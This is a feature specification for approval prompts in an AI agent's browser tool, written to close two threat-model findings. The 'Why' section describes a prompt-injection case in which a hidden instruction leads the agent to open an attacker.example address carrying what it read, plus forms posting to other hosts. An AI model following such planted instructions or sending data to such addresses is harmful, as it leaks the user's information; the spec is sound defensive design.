# Spec: The browser asks before a new site, and shows where a form sends

- **Feature**: 055-browser-asks
- **Date**: 2026-12-13
- **Threat model**: findings F2 and F7 (browser group 1)
- **Decision**: ADR 0053

## Why

The threat model found two ways an agent's browser can send what the
agent knows to a site nobody chose:

- **F2.** `browser.open` and `browser.read` went to any public address
  without asking. An instruction hidden in a page, a mail or a note could
  have the agent open `https://attacker.example/?d=<what it read>`, and
  the address alone carries the data away.
- **F7.** The submit card named the page's site and the button, but not
  where the form sends. A form on a trusted site can post to another
  host, and a standing rule for the site covered any form on it.

## What the person sees

1. The first time the agent opens or reads a site in a chat, the person
   is asked: **"Open a new site?"**, with the whole address. Yes opens
   it; Always allow makes a standing rule for that site.
2. After a yes, other pages on that site, and its subdomains, open
   without asking for the rest of that chat.
3. In another chat, or another run of a schedule or goal, the site asks
   again (the person chose "once a site, a chat").
4. A link on a page that goes to a site not opened in this chat is not
   clicked: the agent is told to open its address with `browser.open`,
   which asks.
5. The submit card shows **Sends to**: the host the form posts to. A
   standing rule for a submit covers that site's forms only when they
   send to the hosts the rule names.

## Requirements

- FR-001 `browser.open` and `browser.read` ask, with the whole address,
  when the address's host is neither a host opened in this chat nor a
  subdomain of one.
- FR-002 A successful `browser.open` or `browser.read` records its host
  for the chat; records are kept seven days.
- FR-003 A chat is the agent plus the chat it runs in; a run with no chat
  (a schedule or a goal) is its own.
- FR-004 Always allow on that ask is a standing rule for the site.
- FR-005 `browser.click` refuses a link whose host is not opened in this
  chat, and clicks nothing.
- FR-006 `browser.submit` takes `sends_to`, the host the form sends to as
  the snapshot shows it; it must match the page, or the call is refused.
- FR-007 The submit card shows Sends to as a site; a standing submit rule
  is scoped by site and by sends_to. An operator rule with no
  `--sends_to` covers only forms that send to the site itself.
- FR-008 The eval's approver treats Address and Sends to as addresses:
  an approval that shows one the task didn't expect is denied.

## Out of scope (next pull requests)

- Holding the browser's non-GET requests until the person says yes (F1,
  CDP Fetch), and a hit test so a click lands on the element named.
- The values typed into a form on the submit card (needs a core change).
- Redirects and script navigations to another host after a page opens;
  the egress port still refuses the home network.
- Sites by registrable domain (public suffix list): for now a site is the
  exact host and its subdomains.
